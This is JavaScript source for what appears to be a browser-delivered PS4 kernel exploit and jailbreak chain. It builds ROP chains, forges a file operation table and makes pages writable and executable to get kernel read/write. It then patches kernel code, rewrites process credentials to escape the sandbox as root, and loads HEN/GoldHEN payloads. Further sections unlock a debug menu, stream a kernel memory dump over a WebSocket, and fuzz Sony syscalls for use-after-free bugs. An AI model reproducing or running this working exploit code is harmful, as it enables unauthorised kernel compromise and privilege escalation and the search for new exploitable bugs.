    const SCAN_WIN = 0x1000;
    const SCAN_PRE = 0x200;
    const scanBuf = alloc(SCAN_WIN + 16);
    wipe(scanBuf, SCAN_WIN + 16);
    const scanRef = alloc(16);
    pokeAt(scanRef, 0, plus(kbase, K.swap_rbp - SCAN_PRE));

    const scanR = shot.take(function (c) {
      c.load_rax(scanRef.at);
      c.grab(scanBuf.at, SCAN_WIN);
    }, 0x400);

    say("[1b] gadget scan: " + (scanR === null ? ("null -- " + shot.why) : ("chain=" + scanR)));

    if (ran(scanR)) {
      const sb = rdbuf(scanBuf.at, SCAN_WIN);
      let hit = -1;
      for (let i = 0; i < SCAN_WIN - 2; i++) {
        if (sb[i] === 0x4E && sb[i + 1] === 0x95 && sb[i + 2] === 0xC3) { hit = i; break; }
      }
      if (hit >= 0) {
        const realRVA = K.swap_rbp - SCAN_PRE + hit;
        const delta = realRVA - K.swap_rbp;
        say("[1b] swap_rbp at scan+" + hit + " rva=0x" + realRVA.toString(16)
            + (delta !== 0 ? (" (shifted " + delta + ")") : " (same)"));
        K.swap_rbp = realRVA;
      } else {
        say("[1b] swap_rbp 4e95c3 not in window -- using original, expect crash");
      }
    } else {
      say("[1b] scan shot missed -- using original K.swap_rbp");
    }
  }


  const kat = function (rva) { return plus(kbase, rva); };

  /* ---- handles and mappings, in one chain ------------------------------ */

  let probe = -1, node = null;
  for (let i = 0; i < PROBE_NODES.length && probe < 0; i++) {
    probe = sc(S.open, cstr(PROBE_NODES[i]).at, 0).i32;
    if (probe >= 0) node = PROBE_NODES[i];
  }
  if (probe < 0) { say("[2] no device node opened for the probe descriptor"); return false; }

  for (let off = 0; off <= HOST.last - HOST.free - 4; off += 4) {
    if (rd4(plus(hostFree, off)) !== 0) {
      say("[2] the spare room behind libc is occupied -- nothing written");
      return false;
    }
  }
  say("[2] probe fd " + probe + " on " + node + ", " + (HOST.last - HOST.free)
      + " bytes of spare room behind libc");

  /* How far the kernel side has to be walked. The listing already told us
     where the host page sits; one entry of slack, and never more than the
     table we allocated for. */
  let reach = TUNE.entries;
  if (MAPS) {
    for (let i = 0; i < MAPS.length; i++) {
      const a0 = MAPS[i][0], b0 = MAPS[i][1];
      const above = a0.hi < hostPage.hi || (a0.hi === hostPage.hi && a0.low <= hostPage.low);
      const below = hostPage.hi < b0.hi || (hostPage.hi === b0.hi && hostPage.low < b0.low);
      if (above && below) { reach = Math.min(TUNE.entries, i + 2); break; }
    }
  }
  say("[3a] walking " + reach + " of " + TUNE.entries + " entries"
      + (MAPS ? (", " + MAPS.length + " mapped") : ""));

  const note = alloc(128), ftab = alloc(0x100);
  const maps = alloc(TUNE.entries * TUNE.stride + 0x100);
  wipe(note, 128); wipe(ftab, 0x100); wipe(maps, TUNE.entries * TUNE.stride);

  /* Four shots or three: the walk through the mapping list can ride along
     with the handle chain or cost a shot of its own. Separate is the form
     that has evidence behind it; merged is one shot fewer, and so one more
     chance of the hole being won by something else. */
  const merged = ((ctx.params && ctx.params.get("shots")) || "3") === "3";

  const walkLoop = function (c) {
    for (let k = 0; k < reach; k++) {
      const src = c.grab(plus(maps.at, k * TUNE.stride), TUNE.stride);
      c.load_rax(c.where(src));
      c.gad("load8");
    }
  };

  const r2 = shot.take(function (c) {
    c.slot(kat(K.swap_rbp));
    c.save_rax(note.at);
    c.slot(kat(K.swap_rbp));
    c.load_rax(note.at);
    c.follow(0);
    c.follow(-0x148);                 /* thread */
    c.save_rax(plus(note.at, 8));
    c.gad("load8");                   /* process */
    c.save_rax(plus(note.at, 16));
    c.follow(0x48);                   /* descriptor table */
    c.follow(0);                      /* open file array */
    c.follow(probe * 8);              /* our file */
    c.save_rax(plus(note.at, 40));
    c.gad("load8");                   /* its operation table */
    c.save_rax(plus(note.at, 48));
    c.grab(ftab.at, 0x58);

    if (merged) {
      c.load_rax(plus(note.at, 16));  /* process again, memcpy clobbered rax */
      c.follow(0x168);                /* address space */
      c.gad("load8");                 /* first mapping */
      walkLoop(c);
    }
  }, merged ? 0x1000 + reach * 0x100 : 0x1000);

  const file = qAt(note, 40), ops = qAt(note, 48);
  say("[3] chain=" + (r2 === null ? ("null -- " + shot.why) : r2) + " file=" + text(file) + " ops=" + text(ops));
  if (!inHeap(file) || !inText(ops)) {
    say("    handles implausible -- nothing written"); STATE.retry = true; return false;
  }

  let sane = 0;
  for (let k = 0; k < 10; k++) if (inText(qAt(ftab, k * 8))) sane++;
  if (sane < 6) { say("    operation table unusable, " + sane + " of 10"); return false; }

  let r2b = -1;
  if (!merged) {
    r2b = shot.take(function (c) {
      c.slot(kat(K.swap_rbp));
      c.save_rax(note.at);
      c.slot(kat(K.swap_rbp));
      c.load_rax(note.at);
      c.follow(0);
      c.follow(-0x148);               /* thread */
      c.gad("load8");                 /* process */
      c.follow(0x168);                /* address space */
      c.gad("load8");                 /* first mapping */
      walkLoop(c);
    }, 0x1000 + reach * 0x100);
    say("[3b] address space walked, chain="
        + (r2b === null ? ("null -- " + shot.why) : r2b));
    if (!ran(r2b)) {
      say("    the chain did not run -- the hole was refilled with a real object");
      STATE.retry = true;
      return false;
    }
  }



  /* ---- the mapping that covers the host page --------------------------- */

  let hit = null, walked = 0;
  for (let k = 0; k < reach; k++) {
    const from = qAt(maps, k * TUNE.stride + 0x20);
    const upto = qAt(maps, k * TUNE.stride + 0x28);
    if (from.low === 0 && from.hi === 0 && upto.low === 0 && upto.hi === 0) break;
    /* the list is circular and its head spans the whole address space, so it
       matches everything. Anything wider than a terabyte is that head. */
    if (upto.hi - from.hi > 0x100) break;
    walked = k + 1;
    const above = from.hi < hostPage.hi || (from.hi === hostPage.hi && from.low <= hostPage.low);
    const below = hostPage.hi < upto.hi || (hostPage.hi === upto.hi && hostPage.low < upto.low);
    if (above && below) { hit = k; break; }
  }
  if (hit === null) { say("[4] no mapping covers the host page, " + walked + " walked"); return false; }
  /* the address of entry k is the forward pointer of entry k-1, so the first
     entry has nothing to take it from */
  if (hit === 0) { say("[4] the host page is the first mapping -- cannot address it"); return false; }

  const rights = maps.dv.getUint32(hit * TUNE.stride + 0x5c, true);
  const locked = maps.dv.getUint32(hit * TUNE.stride + 0x88, true);
  const here = qAt(maps, (hit - 1) * TUNE.stride + 0x08);
  const now = rights % 256, ceiling = Math.floor(rights / 256) % 256;

  say("[4] mapping " + hit + " at " + text(here) + " rights=0x" + now.toString(16)
      + " ceiling=0x" + ceiling.toString(16));
  if (locked % 2 === 1 || !inHeap(here) || now === 0 || ceiling === 0
      || Math.floor(now / 4) % 2 !== 1) {
    say("    not the mapping we want -- nothing written"); return false;
  }

  /* ---- widen it, take over the file, run the bootstrap ----------------- */

  /* the page already reads and executes; all it lacks is write. Touching the
     execute bit here is what broke every earlier attempt. */
  let widened = rights;
  if (Math.floor(widened / 0x200) % 2 === 0) widened += 0x200;

  const wRights = alloc(16); wRights.dv.setUint32(0, widened >>> 0, true);
  const wTable = alloc(16); pokeAt(wTable, 0, ftab.at);
  pokeAt(ftab, 0x18, hostFree);                      /* the ioctl slot */

  const r3 = shot.take(function (c) {
    c.put(plus(here, 0x5c), wRights.at, 4);
    c.put(plus(file, 0x08), wTable.at, 8);
  });
  say("[5] widen and hook: " + (r3 === null ? ("null -- " + shot.why) : r3));
  if (!ran(r3)) { say("    chain did not run -- kernel untouched"); STATE.retry = true; return false; }

  if (sc(S.mprotect, hostPage, 0x1000, 7).i32 !== 0) {
    say("    page did not turn writable -- not calling into it"); return false;
  }
  const boot = unhex(BOOTSTRAP);
  /* fixup: BOOTSTRAP hardcodes offsets 0x1FAADA and 0x1FAADD which are
     in the +1024 shift range on 14.02. Adjust displacement bytes in the
     machine code: c6 81 [DA AA 1F 00] 37 → c6 81 [DA AE 1F 00] 37 */
  if (K.anchor === 0xe6c30) {
    for (let bi = 0; bi < boot.length - 6; bi++) {
      if (boot[bi] === 0xc6 && boot[bi+1] === 0x81 && boot[bi+3] === 0xaa
          && boot[bi+4] === 0x1f && boot[bi+5] === 0x00 && boot[bi+6] === 0x37) {
        boot[bi+3] = 0xae;
        say("[5b] bootstrap fixup: offset byte at +" + bi + " shifted aa->ae (+0x400)");
      }
    }
  }

  wrbuf(hostFree, boot);
  if (!sameBytes(rdbuf(hostFree, boot.length), boot)) {
    say("    bootstrap did not stick"); return false;
  }

  const m1 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
  const before = sc(S.mprotect, v(m1.lo, m1.hi), 0x4000, 7).i32;
  sc(S.ioctl, probe, 0xC0000000 + (8 * 0x10000) + (97 * 0x100) + 1, alloc(64).at);
  const m2 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
  const after = sc(S.mprotect, v(m2.lo, m2.hi), 0x4000, 7).i32;

  /* The file has to go back before anything closes it, or fo_close walks into
     the forged table. The gate is planted by now, so that one word need not
     cost another trigger: each trigger is a chance for a foreign allocation
     to win the hole, and the pivot then loads a stack pointer out of someone
     else's object. The trigger stays as the fallback -- when the bootstrap
     did not run, there is no gate to write through. */
  const k = openRing0(hostFree);
  const thread = (before !== 0 && after === 0) ? k.thread() : null;
  const gated = thread !== null && inHeap(thread);

  if (!(gated && k.write_v(plus(file, 0x08), ops))) {
    const wOld = alloc(16); pokeAt(wOld, 0, ops);
    shot.take(function (c) { c.put(plus(file, 0x08), wOld.at, 8); });
  }
  sc(S.close, probe);

  if (before === 0 || after !== 0) {
    say("[6] kernel unchanged, rwx " + before + " before and " + after + " after -- "
        + shot.fired + " shots used");
    return false;
  }
  say("[6] kernel patched, rwx is open -- " + shot.fired + " shots used");

  /* ---- everything from here runs through the gate ---------------------- */

  if (!gated) { say("[7] the gate did not answer"); return false; }
  const base2 = k.base();
  if (!base2 || !same(base2, kbase)) {
    say("[7] the gate reports " + (base2 ? text(base2) : "nothing")
        + ", the leak said " + text(kbase));
    return false;
  }
  say("[7] gate is live, thread " + text(thread));

  /* From here the kernel is open AND the handles are armed. Any abort
     between here and [10] used to leave them that way. The next process exit
     then ends every fo_close in apmclose -> destroy_dev_sched, the exit never
     completes, and the browser cannot even be restarted -- closing it IS that
     exit. Only a console restart recovers from it. `ofs` hangs off `thread`
     alone, so it can be derived here. */
  const failOut = function (why) {
    say(why);
    try {
      const p0 = k.read_v(plus(thread, 0x08));
      const f0 = p0 && k.read_v(plus(p0, 0x48));
      const o0 = f0 && k.read_v(f0);
      if (o0 && inHeap(o0)
          && teardown(k, kbase, o0, shot.devs, shot.queues, hostFree))
        say("handles defused after the failure -- this page may close");
      else
        say("the handles are NOT defused -- do not close this page, cold boot instead");
    } catch (e) {
      say("teardown threw: " + ((e && e.message) || e));
    }
    return false;
  };


  /* ---- resolve patch offsets for this firmware ------------------------- */
  {
    const SHIFTS = [0, 16, 768, 864, 880, 992, 1024, 1152, 1200, 1280];
    let adj = 0;
    for (let i = 0; i < PATCHES.length; i++) {
      const off = PATCHES[i][0];
      const nb = unhex(PATCHES[i][1]);
      const cur = k.read(kat(off), nb.length);
      if (cur && sameBytes(cur, nb)) continue;

      let expect1 = (nb[0] === 0xEB) ? 0x75 : -1;
      if (nb[0] === 0x90 && nb.length > 1 && nb[1] === 0xE9) expect1 = 0x0F;

      if (expect1 < 0) continue;
      if (cur && cur[0] === expect1) continue;

      let best = -1;
      for (let s = 0; s < SHIFTS.length; s++) {
        const t = k.read(kat(off + SHIFTS[s]), 1);
        if (t && t[0] === expect1) { best = SHIFTS[s]; break; }
      }
      if (best > 0) {
        say("[7b] " + PATCHES[i][2] + " shifted +" + best + " -> 0x" + (off + best).toString(16));
        PATCHES[i][0] = off + best;
        adj++;
      } else {
        say("[7b] " + PATCHES[i][2] + " at 0x" + off.toString(16) + " unresolved");
      }
    }
    if (adj > 0) say("[7b] adjusted " + adj + " patch offsets for this firmware");
  }

  if (!k.apply(kbase, PATCHES)) { return failOut("[8] the patch pass did not return"); }
  let done = 0, failed = null;
  for (let i = 0; i < PATCHES.length; i++) {
    const bytes = unhex(PATCHES[i][1]);
    const got = k.read(kat(PATCHES[i][0]), bytes.length);
    if (got && sameBytes(got, bytes)) done++; else failed = failed || PATCHES[i][2];
  }
  say("[8] " + done + " of " + PATCHES.length + " kernel patches in place"
      + (failed ? (" -- first missing: " + failed) : ""));
  if (done < PATCHES.length) { return failOut("     refusing to go on with a half patched kernel"); }

  const proc = k.read_v(plus(thread, 0x08));
  const fdt = proc && k.read_v(plus(proc, 0x48));
  const ofs = fdt && k.read_v(fdt);
  if (!ofs || !inHeap(ofs)) { return failOut("[9] descriptor table unreadable"); }

  /* ---- out of the sandbox --------------------------------------------- */

  const ucred = proc && k.read_v(plus(proc, 0x40));
  if (!ucred || !inHeap(ucred)) { return failOut("[9] no credentials"); }

  const z4 = new Uint8Array([0, 0, 0, 0]);
  const offs = [0x04, 0x08, 0x0c, 0x14];
  for (let i = 0; i < offs.length; i++) k.write(plus(ucred, offs[i]), z4);
  k.write(plus(ucred, 0x10), new Uint8Array([1, 0, 0, 0]));   /* cr_ngroups */

  const prison0 = k.read_v(kat(K.prison0));
  if (!prison0 || !inText(prison0)) {
    return failOut(
      "[9] prison0 pointer is " + (prison0 ? text(prison0) : "unreadable")
        + " -- not touching credentials",
    );
  }
  k.write_v(plus(ucred, 0x30), prison0);                      /* cr_prison */
  const caps = new Uint8Array(16); caps.fill(0xff);
  k.write(plus(ucred, 0x60), caps);

  const rootvnode = k.read_v(kat(K.rootvnode));
  if (!rootvnode || !inHeap(rootvnode)) { return failOut("[9] rootvnode is not set"); }
  k.write_v(plus(fdt, 0x10), rootvnode);                      /* fd_rdir */
  k.write_v(plus(fdt, 0x18), rootvnode);                      /* fd_jdir */

  if (sc(S.getuid).i32 !== 0) { return failOut("[9] still not root"); }
  say("[9] jailbroken, uid 0");

  /* ---- hand the host its kernel interface ------------------------------ */

  const iface = {
    base: kbase,
    curproc: proc,
    curproc_fd: fdt,
    curproc_ofiles: ofs,
    thread: thread,
    read: function (at, len) {
      const out = new Uint8Array(len);
      let got = 0;
      while (got < len) {
        const n = Math.min(len - got, STAGE_MAX);
        const s = k.read(plus(at, got), n);
        if (!s) return null;
        out.set(s, got); got += n;
      }
      return out;
    },
    write: function (at, bytes) {
      let done2 = 0;
      while (done2 < bytes.length) {
        const n = Math.min(bytes.length - done2, STAGE_MAX);
        if (!k.write(plus(at, done2), bytes.subarray(done2, done2 + n))) return false;
        done2 += n;
      }
      return true;
    },
    read8: function (at) { return k.read_v(at); },
    write8: function (at, q) { return k.write_v(at, q); },
    /* On this platform the loader tables are text relative -- the PS4 row
       carries PRISON0 0x111fa18 and ROOTVNODE 0x2136e90, the same values used
       above against this base -- so data_base holds it too. */
    data_base: kbase,
  };

  /* Every attempt leaves device handles and a queue behind. Closing them now
     kills the console, and leaving them kills it when the process exits.
     release_handles does neither; it has to run before anything closes. */
  iface.devs = shot.devs;
  iface.queues = shot.queues;
  if (ctx.state) ctx.state.afterglow = iface;

  say("[10] kernel interface is live -- " + shot.devs.length + " handles held open");

  /* straight away, not on request: in this host the process can die at any
     moment and that is the moment this prevents */
  iface.defused = teardown(k, kbase, ofs, shot.devs, shot.queues, hostFree);
  say(iface.defused
      ? "handles defused -- this page may close"
      : "the handles are NOT defused -- do not let this page close");

  say("[post] starting payload dispatch");
  const want = (ctx.params && ctx.params.get("payload"));
  const mode = (ctx.params && ctx.params.get("mode")) || "";
  say("[post] mode=" + mode + " payload=" + String(want));
  try {
    if (mode === "kpstep") {
      say("[post] entering kpstep path");
      iface.payload = await loadKpayloadSteps(k, kbase, hostFree);
      if (!iface.payload) say("[post] kpayload steps did not complete cleanly");
    } else if (want) {
      say("[post] mode=" + mode + " -- " + (mode === "goldhen" ? "PhantomHEN enabler path" : "generic payload path"));
      iface.payload = (mode === "goldhen")
        ? await loadEnabler(want || "goldhen.bin", k, kbase, hostFree, prefetchedPayload)
        : await loadPayload(want || "hen.bin", prefetchedPayload);
    } else {
      say("[post] no payload path matched -- skipping");
    }
  } catch (plErr) {
    say("[post] payload error: " + (plErr && plErr.message ? plErr.message : String(plErr)));
    iface.payload = false;
  }
  /* ---- enable debug settings ---- */
  /* skip the heavy kernel text/data scan when kpstep already applied patches */
  if (mode === "kpstep") { say("[dbg] skipped -- kpayload handles debug settings"); }
  else try { (function () {
    var TEXT_SIZE = 0xCFE880;
    var DATA_OFF  = 0x1520000;

    /* pass 1: find "rcmgr_debug_menu" in kernel text */
    var c = k.begin();
    c.hex("48bf").qw(kbase);
    c.hex("48be").qw(plus(kbase, TEXT_SIZE));
    c.hex("48ba").qw(v(0x676d6372, 0x65645f72));
    c.hex("4839f7").hex("730b");
    c.hex("483917").hex("740b");
    c.hex("4883c701").hex("ebf0");
    c.hex("4831c0").hex("eb03");
    c.hex("4889f8");
    c.hex("49ba").qw(plus(k.at, OUT));
    c.hex("498902");
    if (!k.run()) return;
    var strAddr = k.out();
    if (!strAddr || isZero(strAddr)) return;

    /* verify tail bytes = "bug" */
    var tail = k.read(plus(strAddr, 8), 8);
    if (!tail || tail[0] !== 0x62 || tail[1] !== 0x75 || tail[2] !== 0x67) return;

    /* pass 2: find oid_name pointer in data */
    var c2 = k.begin();
    c2.hex("48bf").qw(plus(kbase, DATA_OFF));
    c2.hex("48be").qw(plus(kbase, DATA_OFF + 0x700000));
    c2.hex("48ba").qw(strAddr);
    c2.hex("4839f7").hex("730b");
    c2.hex("483917").hex("740b");
    c2.hex("4883c708").hex("ebf0");
    c2.hex("4831c0").hex("eb03");
    c2.hex("4889f8");
    c2.hex("49ba").qw(plus(k.at, OUT));
    c2.hex("498902");
    if (!k.run()) return;
    var hit = k.out();
    if (!hit || isZero(hit)) return;

    /* read handler from oid_name + 0x08 */
    var fn = k.read_v(plus(hit, 0x08));
    if (!fn || isZero(fn)) return;
    var fnRva = (fn.low - kbase.low) >>> 0;
    if (fnRva >= TEXT_SIZE) return;

    /* read first 80 bytes of handler */
    var body = k.read(fn, 80);
    if (!body) return;

    /* find first CALL (E8) followed by TEST (85) = rcmgr permission check */
    var target = null;
    for (var i = 0; i < body.length - 6; i++) {
      if (body[i] === 0xe8 && body[i + 5] === 0x85) {
        var d = body[i+1] | (body[i+2]<<8) | (body[i+3]<<16) | (body[i+4]<<24);
        if (d >= 0x80000000) d -= 0x100000000;
        var ct = fnRva + i + 5 + d;
        if (ct > 0 && ct < TEXT_SIZE) {
          target = ct;
          say("[dbg] rcmgr check at rva 0x" + ct.toString(16));
          break;
        }
      }
    }

    if (target === null) { say("[dbg] no CALL+TEST in handler"); return; }

    /* also find second CALL+TEST if present */
    var target2 = null;
    for (var j = i + 5; j < body.length - 6; j++) {
      if (body[j] === 0xe8 && body[j + 5] === 0x85) {
        var d2 = body[j+1] | (body[j+2]<<8) | (body[j+3]<<16) | (body[j+4]<<24);
        if (d2 >= 0x80000000) d2 -= 0x100000000;
        var ct2 = fnRva + j + 5 + d2;
        if (ct2 > 0 && ct2 < TEXT_SIZE && ct2 !== target) {
          target2 = ct2;
          say("[dbg] rcmgr check2 at rva 0x" + ct2.toString(16));
          break;
        }
      }
    }

    /* patch: mov eax, 1; ret = B8 01 00 00 00 C3 (split into 4+2 for k.apply) */
    var plist = [
      [target, "b8010000", "rcmgr1a"],
      [target + 4, "00c3", "rcmgr1b"]
    ];
    if (target2 !== null) {
      plist.push([target2, "b8010000", "rcmgr2a"]);
      plist.push([target2 + 4, "00c3", "rcmgr2b"]);
    }
    k.apply(kbase, plist);
    say("debug menu enabled -- go to Settings");
  })(); } catch (dbgErr) { say("[dbg] debug menu scan failed: " + (dbgErr && dbgErr.message ? dbgErr.message : String(dbgErr))); }

  say("[dump-check] dump=" + (ctx.params ? ctx.params.get("dump") : "no-params"));
  /* ---- kernel dumper (triggered by ?dump=kernel) ---- */
  if (typeof location !== "undefined" && location.search.indexOf("dump=kernel") !== -1) {
    (function () {
      var TEXT_SIZE = 0xCFE880;
      var DATA_OFF  = 0x1520000;
      var DATA_SIZE = 0x6065F0;
      var CHUNK     = 0x400;

      say("[dump] opening ws://" + window.location.hostname + ":1338 ...");
      var ws = new WebSocket("ws://" + window.location.hostname + ":1338");
      ws.binaryType = "arraybuffer";

      ws.onerror = function () { say("[dump] ws error"); };
      ws.onclose = function () { say("[dump] ws closed"); };

      ws.onopen = function () {
        /* send header */
        ws.send(JSON.stringify({
          text_size: TEXT_SIZE,
          data_off:  DATA_OFF,
          data_size: DATA_SIZE,
          kbase_lo:  kbase.low >>> 0,
          kbase_hi:  kbase.hi >>> 0
        }));

        var segments = [
          { name: "text", off: 0,        size: TEXT_SIZE },
          { name: "data", off: DATA_OFF, size: DATA_SIZE }
        ];
        var seg = 0;
        var pos = 0;

        function pump() {
          var s = segments[seg];
          var batch = 0;
          while (pos < s.size && batch < 128) {
            var len = Math.min(CHUNK, s.size - pos);
            var data = k.read(plus(kbase, s.off + pos), len);
            if (!data) { say("[dump] read fail at " + s.name + "+0x" + pos.toString(16)); ws.send("ABORT"); ws.close(); return; }
            var copy = new ArrayBuffer(data.length);
            new Uint8Array(copy).set(data);
            ws.send(copy);
            pos += len;
            batch++;
          }
          if (pos >= s.size) {
            say("[dump] " + s.name + " done (" + s.size + " bytes)");
            seg++;
            pos = 0;
            if (seg >= segments.length) {
              ws.close();
              say("[dump] kernel dump complete");
              return;
            }
          } else {
            var pct = Math.floor((pos * 100) / s.size);
            say("[dump] " + s.name + " " + pct + "%");
          }
          setTimeout(pump, 1);
        }
        pump();
      };
    })();
  }

  say("done -- jailbroken, rwx open, syscall 11 is a kexec gate"
      + (iface.payload ? ", enabler running" : ""));
  say("========================================");
  say("  JAILBREAK COMPLETE -- FW " + (host().state && host().state.fw ? host().state.fw : "14.xx"));
  say("  Patches: " + done + "/" + PATCHES.length);
  say("  Debug Settings: check PS4 Settings");
  say("========================================");
  return iface;
}

/* ------------------------------------- panic-oracle fuzzer (p17)

   One case per page load, chosen from the URL. Nothing here writes a kernel
   byte or patches anything, and every descriptor a case opens is closed
   again, so a case is safe to run twice. The oracle is a freeze: the console
   stops answering and the host never receives the one [kp] result line every
   case emits on its way out. A boot that merely got an error still answers,
   so "no result" means the case itself wedged the kernel.

     ?afterglow=fuzz&step=N            run case N of FUZZ_CASES
     ?afterglow=fuzz&case=NAME         run a case by name
     ?afterglow=fuzz&case=list         print the table and stop
     ?afterglow=fuzz&step=N&gap=..&early=..&busy=..&cmd=..   AIO knobs
     ?afterglow=fuzz&case=mutate&nr=N&narg=N&seed=N          raw mutator

   The lifecycle cases are the point: Sony's id-table objects (evf, osem,
   namedobj, blockpool) are the only ungated surface with create/delete
   pairs, and a double delete or a use-after-close there is exactly the
   class of bug the 14.04 port needs. Every case destroys what it creates. */

const FZAIO = { submit: 669, del: 662, poll: 664, wait: 663, cancel: 666, pair: 135 };

const FZNR = {
  evf_create: 538, evf_delete: 539, evf_open: 540, evf_close: 541,
  evf_wait: 542, evf_trywait: 543, evf_set: 544, evf_clear: 545,
  evf_cancel: 546, qmemprot: 547, batch_map: 548, osem_create: 549,
  osem_delete: 550, osem_open: 551, osem_close: 552, osem_wait: 553,
  osem_trywait: 554, osem_post: 555, osem_cancel: 556,
  namedobj_create: 557, namedobj_delete: 558, debug_init: 560,
  virtual_query: 572, is_in_sandbox: 585, mname: 588,
  thr_get_name: 616, free_stack: 620, ipmimgr_call: 622, vmtstamp: 624,
  physhm_unlink: 630, thr_suspend_ucontext: 632, thr_resume_ucontext: 633,
  thr_get_ucontext: 634, thr_set_ucontext: 635, set_phys_fmem_limit: 637,
  utc_to_localtime: 638, localtime_to_utc: 639, set_uevt: 640,
  set_chicken_switches: 643, blockpool_open: 653, blockpool_map: 654,
  blockpool_unmap: 655, blockpool_batch: 657, blockpool_move: 673,
  virtual_query_all: 674, cpumode_yield: 676, get_phys_page_size: 677,
  pdgetpid: 520, pselect: 522, rctl_remove_rule: 529,
};

/* numbers the generic mutator may touch: the ungated Sony handlers plus the
   AIO family. Anything else is reachable only by naming it with &nr=. */
const FZ_UNGATED = [
  520, 522, 529, 538, 539, 540, 541, 542, 543, 544, 545, 546, 547, 548,
  549, 550, 551, 552, 553, 554, 555, 556, 557, 558, 560, 572, 585, 588,
  616, 620, 622, 624, 630, 632, 633, 634, 635, 637, 638, 639, 640, 643,
  653, 654, 655, 657, 661, 662, 663, 664, 665, 666, 668, 669, 670, 673,
  674, 676, 677,
];

/* Resolve libkernel stubs for an arbitrary number list. seedStubs() only
   looks for the handful in S, and scanSonyStubs() only keeps 500..700, so a
   number like socketpair (135) needs its own pass. Same 16-byte stub shape. */
function fuzzResolve(nums) {
  const c = host();
  const base = c.libkernelBase;
  const missing = [];
  const set = {};
  for (let i = 0; i < nums.length; i++) {
    const n = nums[i];
    if (STATE.stubs[n] || (c.stubAddr && c.stubAddr.has(n))) continue;
    set[n] = 1;
    missing.push(n);
  }
  if (missing.length && base) {
    const limit = (c.off && c.off.k_scan_stage1) || 0x200000;
    for (let o = 0; o < limit; o += 16) {
      const q = c.p.read8(base.add32(o));
      if ((q.low & 0x00ffffff) !== 0xc0c748 || (q.hi >>> 24) !== 0x49) continue;
      const n = ((q.low >>> 24) | ((q.hi & 0x00ffffff) << 8)) >>> 0;
      if (set[n] !== 1) continue;
      STATE.stubs[n] = base.add32(o);
      delete set[n];
    }
  }
  const miss = [];
  for (let i = 0; i < nums.length; i++) {
    const n = nums[i];
    if (!STATE.stubs[n] && !(c.stubAddr && c.stubAddr.has(n))) miss.push(n);
  }
  return miss;
}

export function runFuzz(ctx) {
  STATE.ctx = ctx;
  const P = ctx.params;
  /* The on-screen log clips a mark line at ~140 characters, and a lifecycle
     result is longer than that. Split long [kp] lines at a space so the whole
     result survives on the television as well as in the host log. */
  /* The host's mark() clips a detail at the first "prose" pattern and these
     continuation lines used to start with ".. ", which that clip reads as a
     sentence end -- it printed a single dot and dropped the rest. ">> " is
     inert, so a wrapped line survives intact. */
  const A = function (line) {
    let s = String(line);
    while (s.length > 118) {
      let cut = s.lastIndexOf(" ", 118);
      if (cut < 40) cut = 118;
      say("[kp] " + s.slice(0, cut));
      s = ">> " + s.slice(cut).replace(/^ +/, "");
    }
    say("[kp] " + s);
  };
  const pget = function (k, d) {
    const s = P && P.get(k);
    return s === null || s === "" ? d : s;
  };
  const pnum = function (k, d) { return parseInt(pget(k, String(d)), 10) | 0; };
  /* &from=/&limit= are byte offsets and are naturally written in hex; pnum
     parses base 10 only, which would turn "0x1000" into 0 and scan nothing. */
  const phex = function (k, d) {
    const s = pget(k, null);
    if (s === null) return d >>> 0;
    const n = parseInt(s, /^0x/i.test(s) ? 16 : 10);
    return (isFinite(n) && n >= 0) ? (n >>> 0) : (d >>> 0);
  };

  const out = { ok: false, step: pnum("step", 0), case: pget("case", "") };

  const mk = {
    i32: function (b, o, x) { b.dv.setInt32(o, x | 0, true); },
    u32: function (b, o, x) { b.dv.setUint32(o, x >>> 0, true); },
    ptr: function (b, o, a) {
      b.dv.setUint32(o, a.low >>> 0, true);
      b.dv.setUint32(o + 4, a.hi >>> 0, true);
    },
    g32: function (b, o) { return b.dv.getUint32(o, true); },
    gi32: function (b, o) { return b.dv.getInt32(o, true); },
    cstr: function (s) {
      const b = alloc(s.length + 1);
      for (let i = 0; i < s.length; i++) b.u8[i] = s.charCodeAt(i) & 0xff;
      b.u8[s.length] = 0;
      return b;
    },
    call: function (nr) {
      const args = Array.prototype.slice.call(arguments, 1);
      let r;
      try { r = sc.apply(null, [nr].concat(args)); }
      catch (e) { return { nostub: true, rv: -1, err: -1, why: String((e && e.message) || e) }; }
      if (r.i32 === -1) {
        let e2 = -1;
        try { e2 = host().errno(); } catch (e3) {}
        return { rv: -1, err: e2 };
      }
      return { rv: r.i32 | 0 };
    },
    open: function (path, flags) {
      const c = mk.cstr(path);
      return mk.call(S.open, c.at, flags || 0, 0).rv;
    },
    close: function (fd) { if (fd >= 0) mk.call(S.close, fd); },
    spin: function (ms) { if (ms > 0) { const t = Date.now() + ms; while (Date.now() < t) {} } },
  };

  /* AIO request on a socketpair, the shape the panic server used. gap delays
     the write; early deletes before the request can complete; busy deletes
     while it is still pending. */
  const aioCase = function (gap, early, busy, cmd) {
    const res = {};
    /* URL knobs win over the case's own defaults, so aio-late&gap=200 is the
       same run as aio-gap200 and any case can be re-timed without a rebuild. */
    gap = pnum("gap", gap); early = pnum("early", early);
    busy = pnum("busy", busy); cmd = pnum("cmd", cmd || 1);
    res.gap = gap; res.early = early; res.busy = busy;
    const sv = alloc(8);
    let r = mk.call(FZAIO.pair, 1, 1, 0, sv.at);
    const fdR = mk.gi32(sv, 0), fdW = mk.gi32(sv, 4);
    res.pair = r.rv; res.fds = fdR + "/" + fdW; res.cmd = cmd;
    if (r.rv !== 0 || fdR < 0) return res;
    const sink = alloc(0x40);
    const one = alloc(1); one.u8[0] = 0x41;
    const req = alloc(40);
    mk.i32(req, 8, 1); mk.ptr(req, 16, sink.at); mk.i32(req, 32, fdR);
    const idb = alloc(4), stb = alloc(4);
    r = mk.call(FZAIO.submit, cmd, req.at, 1, 3, idb.at);
    const id = mk.g32(idb, 0);
    res.submit = r.rv; res.id = id;
    if (r.rv !== 0 || id === 0) { mk.close(fdW); mk.close(fdR); return res; }
    const poll = function () {
      for (let i = 0; i < 100; i++) {
        mk.u32(stb, 0, 0);
        mk.call(FZAIO.poll, idb.at, 1, stb.at);
        if ((mk.g32(stb, 0) & 0xff) === 3) break;
        mk.spin(5);
      }
      return mk.g32(stb, 0);
    };
    if (early) {
      const d1 = mk.call(FZAIO.del, idb.at, 1, stb.at);
      res.d1 = d1.rv; res.s1 = mk.gi32(stb, 0);
      const d2 = mk.call(FZAIO.del, idb.at, 1, stb.at);
      res.d2 = d2.rv; res.s2 = mk.gi32(stb, 0);
      mk.spin(gap);
      mk.call(S.write, fdW, one.at, 1);
      res.poll = poll();
